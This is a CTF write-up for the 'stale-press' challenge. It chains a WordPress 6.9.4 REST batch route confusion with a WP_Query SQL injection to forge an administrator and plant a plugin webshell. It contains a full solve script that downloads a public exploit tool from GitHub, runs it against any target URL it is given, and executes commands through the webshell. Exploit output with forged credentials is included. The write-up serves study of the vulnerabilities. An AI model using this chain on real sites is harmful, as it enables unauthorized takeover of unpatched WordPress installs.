---
title: "stale-press"
ctf: "TUCTF 2026"
date: 2026-12-05
summary: "WordPress 6.9.4 dính chuỗi CVE wp2shell: batch route confusion + SQL injection trong WP_Query để forge admin và webshell, flag nằm sau /readflag setuid."
tags:
  - wordpress
  - rce
  - sql-injection
flag: "TUCTF{n0b0dy_upd4t3d_th3_r0b0t1cs_bl0g}"
order: 3
---

## Summary

A stale WordPress **6.9.4** install is vulnerable to "wp2shell": unauthenticated
REST batch route confusion (**CVE-2026-63030**) chained with a `WP_Query`
`author__not_in` SQL injection (**CVE-2026-60137**). The chain forges an
administrator and a plugin webshell; the flag is behind the setuid `/readflag`
helper.

## Solution

### Step 1: Fingerprint

The version is exposed by the generator meta tag, `readme.html`, and the
`?ver=` query string on core assets — all report **6.9.4**. The 6.9 branch is
vulnerable through **6.9.4**; the batch + SQLi pair was fixed in **6.9.5**.

`robots.txt` also leaks `/wp-config.php.bak` with DB credentials. That is a red
herring: MySQL uses socket auth for that user, and the password is not valid on
`wp-login.php`. The real surface is the unauthenticated REST batch endpoint at
`/wp-json/batch/v1`.

### Step 2: Confirm the chain (non-destructive)

The public PoC `0xsha/wp2shell` ships a safe `check` that fingerprints the site
and confirms both primitives without touching data:

```bash
python3 -I wp2shell.py check --insecure https://TARGET
```

```text
[*] WordPress version: 6.9.4  VULNERABLE - full RCE chain
[+] Batch endpoint reachable and unauthenticated (HTTP 207) at https://TARGET/wp-json/batch/v1
[+] Route confusion ACTIVE - categories request answered by the block-renderer handler (block_cannot_read); CVE-2026-63030 confirmed.
[+] SQL injection CONFIRMED - boolean-blind differential over author__not_in (CVE-2026-60137).
[+] Time-based channel also confirmed - baseline 0.90s vs injected 3.92s.
```

The `block_cannot_read` response is the route-confusion tell: a nested batch
re-enters `serve_request()` with a detached trust context. The
`author_exclude` parameter then reaches `WP_Query::author__not_in` as a string,
bypassing the per-element `absint()` (time-blind `SLEEP(3)` confirms the SQLi).

### Step 3: Exploit and read the flag

`solve.py` drives the full chain — anonymous SQLi → forged administrator →
plugin webshell — then runs `/readflag`, the setuid helper at `/` that only the
`flag` group can execute:

```python
#!/usr/bin/env python3
"""stale-press (TUCTF 2026) - full solve.

wp2shell = CVE-2026-63030 (REST /batch/v1 route confusion)
         + CVE-2026-60137 (WP_Query author__not_in SQLi via author_exclude)
Anonymous -> forged admin -> plugin webshell -> /readflag.

Usage: python3 solve.py https://TARGET
Requires: python3 + network access (fetches the public PoC).
"""
import os, re, subprocess, sys, tempfile, urllib.request

TARGET = sys.argv[1] if len(sys.argv) > 1 else "https://TARGET"
TOOL_URL = "https://raw.githubusercontent.com/0xsha/wp2shell/main/wp2shell.py"

work = tempfile.mkdtemp()
tool = os.path.join(work, "wp2shell.py")
urllib.request.urlretrieve(TOOL_URL, tool)

def wp2shell(*args):
    p = subprocess.run(
        [sys.executable, "-I", tool, *args],
        capture_output=True, text=True, timeout=300,
    )
    sys.stderr.write(p.stderr)
    return p.stdout

# 1) Non-destructive confirmation
chk = wp2shell("check", "--insecure", TARGET)
print(chk)
assert "CVE-2026-63030 confirmed" in chk, "route confusion not detected"

# 2) Pre-auth admin + plugin webshell, then execute /readflag
out = wp2shell("shell", "--insecure", "--cmd", "/readflag", TARGET)
print(out)

flag = re.search(r"TUCTF\{[^}]+\}", out)
if not flag:
    sys.exit("flag not found")
print("FLAG:", flag.group(0))
```

Key part of the output:

```text
[+] Administrator created: wp2_a11e312ac0f0 / Wp2!RVCKFgG6ru43X4zuurQS  (borrowed admin id 1)
[+] Authenticated.
[+] Webshell: https://TARGET/wp-content/plugins/wp2shell_8f07c0b9/wp2shell_8f07c0b9.php

TUCTF{n0b0dy_upd4t3d_th3_r0b0t1cs_bl0g}
EXIT:0
```

Cleanup: `shell` deploys a fresh webshell and leaves the generated admin
behind. Remove the webshell directories from the target when finished
(`/var/www/html/wp-content/plugins/wp2shell_*`); the admin account must be
deleted from the DB separately.

## Flag

```text
TUCTF{n0b0dy_upd4t3d_th3_r0b0t1cs_bl0g}
```
